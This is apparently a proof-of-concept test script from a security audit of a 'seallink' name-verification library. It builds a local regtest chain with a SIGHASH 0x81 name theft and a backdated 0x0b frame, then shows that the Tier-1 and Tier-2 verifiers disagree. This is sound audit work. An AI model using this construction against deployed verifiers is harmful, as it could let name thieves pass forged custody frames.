#!/usr/bin/env python3
"""
PoC for F-11 (H2-03, Class I HIGH + Class II MEDIUM):
Tier-2 missing `h_seg` split-brain defeating D23-FIX-07b, post-break `h_c < reg_h <= h_seg`
CHAIN_FRAME_INVALID contradiction in Tier-1 `resolve_name`, and double-break `h_seg_1 < h_seg_2`
streaming ambiguity vs SPEC-02:153.

Demonstrates:
  (1) Real regtest SegWit chain U0(h=11, self-funded FIRSTUPDATE, pol1) ->
      U1(h_seg=12, non-SIGHASH_ALL 0x81 theft pol1->pol2) ->
      U2(h=13, thief SIGHASH_ALL self-update emitting 0x0b with h_c=11 < h_seg=12):
      - Tier-1 `resolve_name` treats 0x0b as inert (`_compromised_breaks == []`, `err is None`).
      - Tier-2 `verify_tier2_name_history_page` (BOTH single-page AND 2-page split across
        `NameHistoryCursor` which lacks `h_seg`) ADMITS with `custody_broken=True` AND
        active `slnk_frame={'action': '0x0b', 'h_c': 11, ...}`!
      - Negative control: post-break `0x0b(h_c=12 >= h_seg=12)` is active in BOTH Tier-1 and Tier-2.
  (3) Post-break `h_c < reg_h <= h_seg` (reg_h=10, h_seg=20, post-break 0x0b(h_c=5) at h=25):
      - `resolve_name(at_height=None)` returns `CHAIN_FRAME_INVALID` (seallink_verifier.py:3355),
        contradicting SPEC-02:153 ("NEVER refusing `CHAIN_FRAME_INVALID`").
      - `resolve_name(at_height=11)` returns clean `(nrec, None)` with 0 breaks.
      - `_scan_confirmed_0x0b_breaks` returns `([], None)`.
      - Negative control: pre-break `0x0b(h_c=5 < reg_h=10)` with no custody break returns
        `CHAIN_FRAME_INVALID`.
  (2) Double-break `h_seg_1=20 < h_seg_2=40` streaming behavior in `resolve_name`:
      - Retains segment-1 `0x0b(h_c=22)` (with `post_break_h_seg=20`), discards segment-2
        backdated `0x0b(h_c=25 < 40)`, and retains segment-2 valid `0x0b(h_c=40)` (with
        `post_break_h_seg=40`) — contrasting with SPEC-02:153's single registration-level
        scalar `h_seg` prose definition.
"""
from __future__ import annotations

import copy
import hashlib
import struct
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[5]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available(), "Draft 2020-12 jsonschema required"

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
GENESIS_RT = "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"


def h32(s: str) -> str:
    return hashlib.sha256(s.encode()).hexdigest()


def der_u(v: int) -> bytes:
    b = v.to_bytes((v.bit_length() + 7) // 8 or 1, "big")
    if b[0] & 0x80:
        b = b"\x00" + b
    return b"\x02" + bytes([len(b)]) + b


def sign_ecdsa_der(z32: bytes, sk_b: bytes, sht: int = 0x01) -> bytes:
    d_i = int.from_bytes(sk_b, "big")
    k_i = int.from_bytes(sl.sha256(b"poc11-ecdsa:" + sk_b + z32 + bytes([sht])), "big") % (sl._N - 1) + 1
    r_pt = sl._point_mul(sl._G, k_i)
    rv = r_pt[0] % sl._N
    sv_i = (pow(k_i, sl._N - 2, sl._N) * (int.from_bytes(z32, "big") + rv * d_i)) % sl._N
    body = der_u(rv) + der_u(sv_i)
    return b"\x30" + bytes([len(body)]) + body + bytes([sht])


def build_raw_tx(ver: int, vins: list, vouts: list) -> bytes:
    has_w = any(w for *_, w in vins)
    out = bytearray(struct.pack("<I", ver))
    if has_w:
        out.extend(b"\x00\x01")
    out.extend(sl._encode_varint(len(vins)))
    for ptx_le, pv, ss_b, seq_i, _ in vins:
        out.extend(ptx_le + struct.pack("<I", pv) + sl._encode_varint(len(ss_b)) + ss_b + struct.pack("<I", seq_i))
    out.extend(sl._encode_varint(len(vouts)))
    for val_s, spk_b in vouts:
        out.extend(struct.pack("<Q", val_s) + sl._encode_varint(len(spk_b)) + spk_b)
    if has_w:
        for *_, w_i in vins:
            out.extend(sl._encode_varint(len(w_i)))
            for it_w in w_i:
                out.extend(sl._encode_varint(len(it_w)) + it_w)
    out.extend(struct.pack("<I", 0))
    return bytes(out)


def mine_rt_hdr(prev_hash_le: bytes, mr_le: bytes, ntime: int) -> bytes:
    target = sl.bits_to_target(0x207FFFFF)
    for nonce in range(100000):
        hdr = struct.pack("<I", 0x00010004) + prev_hash_le + mr_le + struct.pack("<III", ntime, 0x207FFFFF, nonce)
        if int.from_bytes(sl.dsha256(hdr), "little") <= target:
            return hdr
    raise RuntimeError("failed to mine")


def make_block(prev_hash_le: bytes, ntime: int, height: int, txs_parsed: list[dict]) -> dict:
    def mt(leaves: list[bytes]) -> tuple[bytes, list[list[str]]]:
        lvls = [list(leaves)]
        while len(lvls[-1]) > 1:
            cur = lvls[-1]
            if len(cur) % 2 == 1:
                cur = cur + [cur[-1]]
            lvls.append([sl.dsha256(cur[i] + cur[i + 1]) for i in range(0, len(cur), 2)])
        brs = []
        for idx in range(len(leaves)):
            br, pos = [], idx
            for lvl in lvls[:-1]:
                row = lvl + ([lvl[-1]] if len(lvl) % 2 == 1 else [])
                br.append(row[pos ^ 1][::-1].hex())
                pos >>= 1
            brs.append(br)
        return lvls[-1][0], brs

    w_res = b"\x00" * 32
    w_root, w_brs = mt([b"\x00" * 32] + [t["wtxid_le"] for t in txs_parsed])
    cb_raw = build_raw_tx(
        1,
        [(b"\x00" * 32, 0xFFFFFFFF, b"\x02" + struct.pack("<H", height), 0xFFFFFFFF, [w_res])],
        [(5000, b"\x6a\x24\xaa\x21\xa9\xed" + sl.dsha256(w_root + w_res))],
    )
    cb_t = sl.parse_raw_tx(cb_raw)
    t_root, t_brs = mt([cb_t["txid_le"]] + [t["txid_le"] for t in txs_parsed])
    hdr = mine_rt_hdr(prev_hash_le, t_root, ntime)
    bh_le = sl.dsha256(hdr)
    return {
        "height": height,
        "header_hex": hdr.hex(),
        "block_hash_le": bh_le,
        "block_hash": bh_le[::-1].hex(),
        "cb_raw": cb_raw,
        "cb_br": t_brs[0],
        "w_cb_br": w_brs[0],
        "t_brs": t_brs,
        "w_brs": w_brs,
    }


def mk_proof(blk: dict, idx: int, tx_raw: bytes, prev_raw: bytes) -> dict:
    return {
        "block_height": blk["height"],
        "block_hash": blk["block_hash"],
        "block_header_hex": blk["header_hex"],
        "tx_index": idx,
        "tx_hex": tx_raw.hex(),
        "prevout_tx_hex": prev_raw.hex(),
        "coinbase_tx_hex": blk["cb_raw"].hex(),
        "coinbase_merkle_branch": blk["cb_br"],
        "txid_branch": blk["t_brs"][idx],
        "wtxid_branch": blk["w_brs"][idx],
        "wtxid_coinbase_branch": blk["w_cb_br"],
    }


def signed_ntx(prev_t: dict, sk_b: bytes, pk_h: str, out_spk: bytes, extra_vouts: list | None = None, sht: int = 0x01) -> tuple[bytes, dict]:
    vouts = [(1000, out_spk)] + (extra_vouts or [])
    sc = b"\x76\xa9\x14" + sl.hash160(bytes.fromhex(pk_h)) + b"\x88\xac"
    uns = sl.parse_raw_tx(build_raw_tx(0x7100, [(prev_t["txid_le"], 0, b"", 0xFFFFFFFF, [])], vouts))
    sig = sign_ecdsa_der(sl.compute_bip143_sighash(uns, 0, sc, 1000, sht), sk_b, sht=sht)
    raw = build_raw_tx(0x7100, [(prev_t["txid_le"], 0, b"", 0xFFFFFFFF, [sig, bytes.fromhex(pk_h)])], vouts)
    return raw, sl.parse_raw_tx(raw)


def make_base_chain(tip_h: int, network: str = "main", genesis: str = GENESIS_MAIN) -> dict:
    now = 1750000000
    tip_hash = h32(f"poc11-blk-{tip_h}")
    return {
        "network": network,
        "genesis": genesis,
        "tip_height": tip_h,
        "tip_hash": tip_hash,
        "tip_header_time": now - 60,
        "tip_first_sight": now - 60,
        "tip_median_time_past": now - 120,
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "now": now,
        "clock_watermark": now - 10,
        "clock_source": "operational_persisted",
        "comparison_peers": [{"id": "peer1", "healthy": True, "height": tip_h, "hash_at_tip": tip_hash}],
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": tip_hash},
            "end": {"height": tip_h, "hash": tip_hash},
        },
        "blocks": {tip_hash: tip_h},
        "block_times": {str(tip_h): now - 120},
        "txs": {},
        "names": {},
        "name_registrations": {},
        "manifests": {},
    }


def main() -> None:
    # ==========================================================================
    # PART 1: Tier-1 vs Tier-2 h_seg split-brain on real regtest SegWit chain
    #         (single-page AND 2-page split across NameHistoryCursor)
    # ==========================================================================
    sk1, sk2 = sl.deterministic_privkey("poc11-own1"), sl.deterministic_privkey("poc11-thief")
    pk1, pk2 = sl.compressed_pubkey(sk1), sl.compressed_pubkey(sk2)
    pol1, pol2 = {"kind": "key", "pk": pk1}, {"kind": "key", "pk": pk2}
    spk1, _ = sl.compile_script_policy(pol1)
    spk2, _ = sl.compile_script_policy(pol2)

    nm, rand = b"id/poc11split", b"\x11" * 20
    t0 = 1750000000
    b10_h = mine_rt_hdr(b"\x00" * 32, b"\x22" * 32, t0)
    b10_le = sl.dsha256(b10_h)
    tc10 = {
        "height": 10,
        "block_hash": b10_le[::-1].hex(),
        "nbits_hex": "207fffff",
        "epoch_start_time": t0,
        "recent_11_times": [t0 - 10 + i for i in range(11)],
    }

    # U0 @ h=11: self-funded FIRSTUPDATE (pol1)
    tx_nn_r = build_raw_tx(
        0x7100,
        [(b"\xaa" * 32, 0, b"", 0xFFFFFFFF, [])],
        [(1000, sl.encode_name_output("NAME_NEW", spk1, hash20=sl.hash160(rand + nm)))],
    )
    tx_nn = sl.parse_raw_tx(tx_nn_r)
    fu_spk = sl.encode_name_output("NAME_FIRSTUPDATE", spk1, name=nm, rand=rand, value=b"")
    tx_fu_r, tx_fu = signed_ntx(tx_nn, sk1, pk1, fu_spk, sht=0x01)
    blk11 = make_block(b10_le, t0 + 10, 11, [tx_fu])
    p_fu = mk_proof(blk11, 1, tx_fu_r, tx_nn_r)

    # U1 @ h_seg=12: non-SIGHASH_ALL (0x81) theft pol1 -> pol2
    u1_spk = sl.encode_name_output("NAME_UPDATE", spk2, name=nm, value=b"")
    tx_u1_r, tx_u1 = signed_ntx(tx_fu, sk1, pk1, u1_spk, sht=0x81)
    blk12 = make_block(blk11["block_hash_le"], t0 + 20, 12, [tx_u1])
    p_u1 = mk_proof(blk12, 1, tx_u1_r, tx_fu_r)

    # U2 @ h=13: thief SIGHASH_ALL self-update emitting backdated 0x0b(h_c=11 < h_seg=12)
    u2_spk = sl.encode_name_output("NAME_UPDATE", spk2, name=nm, value=b"")
    op0b_11 = sl.encode_opreturn(0x0B, h32("poc11-backdated-0b"), h_c=11)
    tx_u2_r, tx_u2 = signed_ntx(tx_u1, sk2, pk2, u2_spk, extra_vouts=[(0, op0b_11)], sht=0x01)
    blk13 = make_block(blk12["block_hash_le"], t0 + 30, 13, [tx_u2])
    p_u2 = mk_proof(blk13, 1, tx_u2_r, tx_u1_r)

    v_rt = sv.Tier1Verifier(pinned_network="regtest", pinned_genesis=GENESIS_RT, operator_min_depth=1, enabled_modules=sv.ALL_OPTIONAL_MODULES)

    # Tier-1 on identical U0 -> U1 -> U2 history: 0x0b(h_c=11 < h_seg=12) MUST be inert!
    ch_t1 = make_base_chain(tip_h=13, network="regtest", genesis=GENESIS_RT)
    ch_t1["blocks"].update({blk11["block_hash"]: 11, blk12["block_hash"]: 12, blk13["block_hash"]: 13})
    ch_t1["names"]["id/poc11split"] = {
        "registration": {"txid": tx_fu["txid"], "vout": 0},
        "updates": [
            {
                "txid": tx_fu["txid"], "vout": 0, "op": "NAME_FIRSTUPDATE",
                "confirmed_height": 11, "block_hash": blk11["block_hash"],
                "output_script_hex": fu_spk.hex(), "owner_policy": pol1, "firstupdate_self_funded": True,
            },
            {
                "txid": tx_u1["txid"], "vout": 0, "op": "NAME_UPDATE",
                "confirmed_height": 12, "block_hash": blk12["block_hash"],
                "output_script_hex": u1_spk.hex(), "owner_policy": pol2,
                "prev_input": {"txid": tx_fu["txid"], "vout": 0, "witness_policy": pol1, "sighash_bytes": [0x81]},
            },
            {
                "txid": tx_u2["txid"], "vout": 0, "op": "NAME_UPDATE",
                "confirmed_height": 13, "block_hash": blk13["block_hash"],
                "output_script_hex": u2_spk.hex(), "owner_policy": pol2,
                "prev_input": {"txid": tx_u1["txid"], "vout": 0, "witness_policy": pol2, "sighash_bytes": [0x01]},
                "opreturns": [{"script_pubkey_hex": op0b_11.hex(), "value_sat": 0, "vout": 1}],
            },
        ],
    }
    ch_t1["name_registrations"]["id/poc11split"] = [ch_t1["names"]["id/poc11split"]]
    nr_t1, err_t1 = v_rt.resolve_name("id/poc11split", sv.ChainView(ch_t1), require_writer=False)
    print(f"[1a] Tier-1 resolve_name on U0->U1(h_seg=12)->U2(0x0b h_c=11): err={err_t1}, breaks={nr_t1['_compromised_breaks']}")
    assert err_t1 is None and nr_t1["_compromised_breaks"] == []

    # Tier-2 SINGLE-PAGE on identical U0 -> U1 -> U2 history: emits ACTIVE 0x0b(h_c=11)!
    pg_single = {
        "type": "seallink-tier2-name-history/1",
        "network": "regtest",
        "genesis": GENESIS_RT,
        "name": "id/poc11split",
        "registration": {"txid": tx_fu["txid"], "vout": 0},
        "limit": 10,
        "has_more": False,
        "headers": [
            {"height": 10, "header_hex": b10_h.hex()},
            {"height": 11, "header_hex": blk11["header_hex"]},
            {"height": 12, "header_hex": blk12["header_hex"]},
            {"height": 13, "header_hex": blk13["header_hex"]},
        ],
        "updates": [p_fu, p_u1, p_u2],
    }
    r_single = v_rt.verify_tier2_name_history_page(pg_single, pol2, trusted_checkpoint=tc10, current_time=t0 + 40)
    u2_frame_single = r_single.details["verified_updates"][2].get("slnk_frame")
    print(f"[1b] Tier-2 single-page EXPLOIT: verdict={r_single.verdict}, custody_broken={r_single.details.get('custody_broken')}, U2 slnk_frame={u2_frame_single}")
    assert r_single.verdict == "ADMIT"
    assert r_single.details.get("custody_broken") is True
    assert isinstance(u2_frame_single, dict) and u2_frame_single["action"] == "0x0b" and u2_frame_single["h_c"] == 11

    # Tier-2 TWO-PAGE split across NameHistoryCursor (which lacks h_seg!): ALSO emits ACTIVE 0x0b(h_c=11)!
    nc1 = {
        "name": "id/poc11split",
        "registration": {"txid": tx_fu["txid"], "vout": 0},
        "height": 12,
        "txid": tx_u1["txid"],
        "vout": 0,
        "owner_policy": pol2,
        "registration_height": 11,
        "entries_seen": 2,
        "writer_verified": False,
        "tip_value_validated": False,
        "custody_broken": True,
    }
    pg_p1 = {
        "type": "seallink-tier2-name-history/1",
        "network": "regtest",
        "genesis": GENESIS_RT,
        "name": "id/poc11split",
        "registration": {"txid": tx_fu["txid"], "vout": 0},
        "limit": 2,
        "has_more": True,
        "next_cursor": nc1,
        "headers": [
            {"height": 10, "header_hex": b10_h.hex()},
            {"height": 11, "header_hex": blk11["header_hex"]},
            {"height": 12, "header_hex": blk12["header_hex"]},
        ],
        "updates": [p_fu, p_u1],
    }
    r_p1 = v_rt.verify_tier2_name_history_page(pg_p1, pol2, trusted_checkpoint=tc10, current_time=t0 + 40)
    assert r_p1.verdict == "ADMIT"
    cursor_keys = sorted(r_p1.details["next_cursor"].keys())
    assert "h_seg" not in cursor_keys, "NameHistoryCursor schema lacks h_seg"

    pg_p2 = {
        "type": "seallink-tier2-name-history/1",
        "network": "regtest",
        "genesis": GENESIS_RT,
        "name": "id/poc11split",
        "registration": {"txid": tx_fu["txid"], "vout": 0},
        "cursor_height": 12,
        "cursor_txid": tx_u1["txid"],
        "cursor_vout": 0,
        "cursor_owner_policy": pol2,
        "limit": 2,
        "has_more": False,
        "headers": [
            {"height": 12, "header_hex": blk12["header_hex"]},
            {"height": 13, "header_hex": blk13["header_hex"]},
        ],
        "updates": [p_u2],
    }
    r_p2 = v_rt.verify_tier2_name_history_page(
        pg_p2,
        pol2,
        trusted_checkpoint=r_p1.details["next_header_checkpoint"],
        expected_cursor=r_p1.details["next_cursor"],
        current_time=t0 + 40,
    )
    u2_frame_p2 = r_p2.details["verified_updates"][0].get("slnk_frame")
    print(f"[1c] Tier-2 2-page EXPLOIT: P1={r_p1.verdict}, cursor_keys={cursor_keys}, P2={r_p2.verdict}, P2 slnk_frame={u2_frame_p2}")
    assert r_p2.verdict == "ADMIT"
    assert isinstance(u2_frame_p2, dict) and u2_frame_p2["action"] == "0x0b" and u2_frame_p2["h_c"] == 11

    # Negative control for Part 1: post-break 0x0b(h_c=12 >= h_seg=12) IS active in BOTH Tier-1 and Tier-2!
    op0b_12 = sl.encode_opreturn(0x0B, h32("poc11-valid-post-hseg"), h_c=12)
    tx_u2_neg_r, tx_u2_neg = signed_ntx(tx_u1, sk2, pk2, u2_spk, extra_vouts=[(0, op0b_12)], sht=0x01)
    blk13_neg = make_block(blk12["block_hash_le"], t0 + 30, 13, [tx_u2_neg])
    p_u2_neg = mk_proof(blk13_neg, 1, tx_u2_neg_r, tx_u1_r)
    pg_neg = {
        **pg_single,
        "headers": pg_single["headers"][:3] + [{"height": 13, "header_hex": blk13_neg["header_hex"]}],
        "updates": [p_fu, p_u1, p_u2_neg],
    }
    r_t2_neg = v_rt.verify_tier2_name_history_page(pg_neg, pol2, trusted_checkpoint=tc10, current_time=t0 + 40)
    ch_t1_neg = copy.deepcopy(ch_t1)
    ch_t1_neg["blocks"][blk13_neg["block_hash"]] = 13
    ch_t1_neg["names"]["id/poc11split"]["updates"][2]["txid"] = tx_u2_neg["txid"]
    ch_t1_neg["names"]["id/poc11split"]["updates"][2]["block_hash"] = blk13_neg["block_hash"]
    ch_t1_neg["names"]["id/poc11split"]["updates"][2]["opreturns"] = [{"script_pubkey_hex": op0b_12.hex(), "value_sat": 0, "vout": 1}]
    ch_t1_neg["name_registrations"]["id/poc11split"] = [ch_t1_neg["names"]["id/poc11split"]]
    nr_t1_neg, err_t1_neg = v_rt.resolve_name("id/poc11split", sv.ChainView(ch_t1_neg), require_writer=False)
    print(f"[1-neg] Post-break 0x0b(h_c=12 >= h_seg=12): Tier-1 breaks={len(nr_t1_neg['_compromised_breaks'])}, Tier-2={r_t2_neg.verdict}/{r_t2_neg.details['verified_updates'][2]['slnk_frame']['h_c']}")
    assert err_t1_neg is None and len(nr_t1_neg["_compromised_breaks"]) == 1 and nr_t1_neg["_compromised_breaks"][0]["h_c"] == 12
    assert r_t2_neg.verdict == "ADMIT" and r_t2_neg.details["verified_updates"][2]["slnk_frame"]["h_c"] == 12

    # ==========================================================================
    # PART 3: Post-break h_c < reg_h <= h_seg -> CHAIN_FRAME_INVALID contradiction
    #         in resolve_name(at_height=None) vs resolve_name(at_height=11) vs _scan_confirmed_0x0b_breaks
    # ==========================================================================
    v_main = sv.Tier1Verifier(pinned_network="main", pinned_genesis=GENESIS_MAIN, operator_min_depth=1)
    sk_thief2 = sl.deterministic_privkey("poc11-thief2")
    pk_thief2 = sl.compressed_pubkey(sk_thief2)
    pol_thief2 = {"kind": "key", "pk": pk_thief2}
    spk_thief2, _ = sl.compile_script_policy(pol_thief2)

    fu_id, u1_id, st1_id = h32("p11-fu"), h32("p11-u1"), h32("p11-st1")
    b10, b11, b20, b25, b30, b40, b45, b46 = [h32(f"p11-b{x}") for x in (10, 11, 20, 25, 30, 40, 45, 46)]

    ch_base = make_base_chain(tip_h=60, network="main", genesis=GENESIS_MAIN)
    ch_base["blocks"].update({b10: 10, b11: 11, b20: 20, b25: 25, b30: 30, b40: 40, b45: 45, b46: 46})
    u_prefix = [
        {
            "txid": fu_id, "vout": 0, "op": "NAME_FIRSTUPDATE",
            "confirmed_height": 10, "block_hash": b10,
            "output_script_hex": sl.encode_name_output("NAME_FIRSTUPDATE", spk1, name=b"id/issuer", rand=b"\x01" * 20, value=b"").hex(),
            "owner_policy": pol1, "firstupdate_self_funded": True,
        },
        {
            "txid": u1_id, "vout": 0, "op": "NAME_UPDATE",
            "confirmed_height": 11, "block_hash": b11,
            "output_script_hex": sl.encode_name_output("NAME_UPDATE", spk1, name=b"id/issuer", value=b"").hex(),
            "owner_policy": pol1,
            "prev_input": {"txid": fu_id, "vout": 0, "witness_policy": pol1, "sighash_bytes": [0x01]},
        },
        {
            "txid": st1_id, "vout": 0, "op": "NAME_UPDATE",
            "confirmed_height": 20, "block_hash": b20,
            "output_script_hex": sl.encode_name_output("NAME_UPDATE", spk2, name=b"id/issuer", value=b"").hex(),
            "owner_policy": pol2,
            "prev_input": {"txid": u1_id, "vout": 0, "witness_policy": pol1, "sighash_bytes": [0x81]},
        },
    ]

    ch_lt_reg = copy.deepcopy(ch_base)
    op0b_5 = sl.encode_opreturn(0x0B, h32("p11-hc5"), h_c=5).hex()
    ch_lt_reg["names"]["id/issuer"] = {
        "registration": {"txid": fu_id, "vout": 0},
        "updates": copy.deepcopy(u_prefix) + [{
            "txid": h32("p11-lt-reg"), "vout": 0, "op": "NAME_UPDATE",
            "confirmed_height": 25, "block_hash": b25,
            "output_script_hex": sl.encode_name_output("NAME_UPDATE", spk2, name=b"id/issuer", value=b"").hex(),
            "owner_policy": pol2,
            "prev_input": {"txid": st1_id, "vout": 0, "witness_policy": pol2, "sighash_bytes": [0x01]},
            "opreturns": [{"script_pubkey_hex": op0b_5, "value_sat": 0, "vout": 1}],
        }],
    }
    ch_lt_reg["name_registrations"]["id/issuer"] = [ch_lt_reg["names"]["id/issuer"]]

    r_live = v_main.resolve_name("id/issuer", sv.ChainView(ch_lt_reg), require_writer=False)
    r_hist = v_main.resolve_name("id/issuer", sv.ChainView(ch_lt_reg), at_height=11, require_writer=False)
    r_scan = v_main._scan_confirmed_0x0b_breaks(ch_lt_reg["names"]["id/issuer"], sv.ChainView(ch_lt_reg))
    print(f"[3] Post-break 0x0b(h_c=5 < reg_h=10 <= h_seg=20): live={r_live[1]}, at_height=11=({r_hist[1]}, breaks={len(r_hist[0]['_compromised_breaks'])}), scan={r_scan}")
    assert r_live[0] is None and r_live[1] == "CHAIN_FRAME_INVALID"
    assert r_hist[0] is not None and r_hist[1] is None and r_hist[0]["_compromised_breaks"] == []
    assert r_scan == ([], None)

    # Negative control for Part 3: pre-break 0x0b(h_c=5 < reg_h=10) with NO custody break refuses CHAIN_FRAME_INVALID
    ch_pre_lt = copy.deepcopy(ch_base)
    ch_pre_lt["names"]["id/issuer"] = {
        "registration": {"txid": fu_id, "vout": 0},
        "updates": [
            u_prefix[0],
            {
                "txid": h32("p11-pre-lt"), "vout": 0, "op": "NAME_UPDATE",
                "confirmed_height": 11, "block_hash": b11,
                "output_script_hex": sl.encode_name_output("NAME_UPDATE", spk1, name=b"id/issuer", value=b"").hex(),
                "owner_policy": pol1,
                "prev_input": {"txid": fu_id, "vout": 0, "witness_policy": pol1, "sighash_bytes": [0x01]},
                "opreturns": [{"script_pubkey_hex": op0b_5, "value_sat": 0, "vout": 1}],
            },
        ],
    }
    ch_pre_lt["name_registrations"]["id/issuer"] = [ch_pre_lt["names"]["id/issuer"]]
    r_pre_lt = v_main.resolve_name("id/issuer", sv.ChainView(ch_pre_lt), require_writer=False)
    print(f"[3-neg] Pre-break 0x0b(h_c=5 < reg_h=10, no break): err={r_pre_lt[1]}")
    assert r_pre_lt[0] is None and r_pre_lt[1] == "CHAIN_FRAME_INVALID"

    # ==========================================================================
    # PART 2: Double-break h_seg_1=20 < h_seg_2=40 streaming behavior
    # ==========================================================================
    t1_0b_id, st2_id, t2_0b_bad_id, t2_0b_ok_id = h32("p11-t1-0b"), h32("p11-st2"), h32("p11-t2-bad"), h32("p11-t2-ok")
    ch_dbl = copy.deepcopy(ch_base)
    ch_dbl["names"]["id/issuer"] = {
        "registration": {"txid": fu_id, "vout": 0},
        "updates": copy.deepcopy(u_prefix) + [
            # Segment 1 [20, 40): Thief 1 emits valid 0x0b(h_c=22 >= h_seg_1=20) at h=30
            {
                "txid": t1_0b_id, "vout": 0, "op": "NAME_UPDATE",
                "confirmed_height": 30, "block_hash": b30,
                "output_script_hex": sl.encode_name_output("NAME_UPDATE", spk2, name=b"id/issuer", value=b"").hex(),
                "owner_policy": pol2,
                "prev_input": {"txid": st1_id, "vout": 0, "witness_policy": pol2, "sighash_bytes": [0x01]},
                "opreturns": [{"script_pubkey_hex": sl.encode_opreturn(0x0B, h32("p11-seg1-22"), h_c=22).hex(), "value_sat": 0, "vout": 1}],
            },
            # Segment 2 break @ h_seg_2=40: Thief 2 steals pol2 -> pol_thief2 with 0x81
            {
                "txid": st2_id, "vout": 0, "op": "NAME_UPDATE",
                "confirmed_height": 40, "block_hash": b40,
                "output_script_hex": sl.encode_name_output("NAME_UPDATE", spk_thief2, name=b"id/issuer", value=b"").hex(),
                "owner_policy": pol_thief2,
                "prev_input": {"txid": t1_0b_id, "vout": 0, "witness_policy": pol2, "sighash_bytes": [0x81]},
            },
            # Segment 2 backdated 0x0b(h_c=25): h_seg_1=20 <= 25 < h_seg_2=40 -> MUST be inert!
            {
                "txid": t2_0b_bad_id, "vout": 0, "op": "NAME_UPDATE",
                "confirmed_height": 45, "block_hash": b45,
                "output_script_hex": sl.encode_name_output("NAME_UPDATE", spk_thief2, name=b"id/issuer", value=b"").hex(),
                "owner_policy": pol_thief2,
                "prev_input": {"txid": st2_id, "vout": 0, "witness_policy": pol_thief2, "sighash_bytes": [0x01]},
                "opreturns": [{"script_pubkey_hex": sl.encode_opreturn(0x0B, h32("p11-seg2-25"), h_c=25).hex(), "value_sat": 0, "vout": 1}],
            },
            # Segment 2 valid 0x0b(h_c=40 >= h_seg_2=40) at h=46 -> retained!
            {
                "txid": t2_0b_ok_id, "vout": 0, "op": "NAME_UPDATE",
                "confirmed_height": 46, "block_hash": b46,
                "output_script_hex": sl.encode_name_output("NAME_UPDATE", spk_thief2, name=b"id/issuer", value=b"").hex(),
                "owner_policy": pol_thief2,
                "prev_input": {"txid": t2_0b_bad_id, "vout": 0, "witness_policy": pol_thief2, "sighash_bytes": [0x01]},
                "opreturns": [{"script_pubkey_hex": sl.encode_opreturn(0x0B, h32("p11-seg2-40"), h_c=40).hex(), "value_sat": 0, "vout": 1}],
            },
        ],
    }
    ch_dbl["name_registrations"]["id/issuer"] = [ch_dbl["names"]["id/issuer"]]
    nr_dbl, err_dbl = v_main.resolve_name("id/issuer", sv.ChainView(ch_dbl), require_writer=False)
    brks = [(b["h_c"], b["inclusion_height"], b.get("post_break_h_seg")) for b in nr_dbl["_compromised_breaks"]]
    print(f"[2] Double-break streaming (h_seg_1=20, h_seg_2=40): err={err_dbl}, breaks(h_c, inc_h, post_break_h_seg)={brks}")
    assert err_dbl is None
    assert brks == [(22, 30, 20), (40, 46, 40)], f"Unexpected streaming breaks: {brks}"

    print("PASS: poc_11_tier2_hseg_and_0x0b_splitbrain")


if __name__ == "__main__":
    main()
